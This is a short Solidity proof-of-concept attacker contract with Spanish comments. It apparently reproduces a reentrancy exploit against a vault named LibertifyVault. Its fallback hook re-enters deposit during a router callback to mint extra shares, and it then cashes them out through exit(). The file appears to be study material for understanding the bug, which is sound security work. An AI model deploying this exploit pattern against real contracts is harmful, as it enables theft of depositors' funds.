// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {LibertifyVault} from "../../src/LibertifyVault.sol";

/// El atacante se pone a sí mismo como ejecutor del swap. Hace uso de fallback para poder 
/// hacer el reentrancy cuando el router llame a callBytes (podría haberse implementado esta función
/// en vez de hacerlo así)

contract EjecutorMalicioso {
    LibertifyVault public immutable vault;
    uint256 private montoAdentro;
    bool private yaEntro; // vuelve a entrar una sola vez (en el PoC real: `nonce % 2`)

    constructor(LibertifyVault _vault) payable {
        vault = _vault;
    }

    function atacar(uint256 montoAfuera, uint256 _montoAdentro) external {
        montoAdentro = _montoAdentro;
        vault.deposit{value: montoAfuera}(address(this)); // depósito de afuera
        vault.exit(); // cobra con las shares de más
    }

     /// Para cobrar lo que paga `exit()`.
    receive() external payable {}

    /// La llamada del router cae acá cuando llama a callBytes
    fallback() external payable {
        if (yaEntro) return; // Queremos evitar entrar más de una vez -> por qué?
        yaEntro = true;
        vault.deposit{value: montoAdentro}(address(this)); 
    }

}
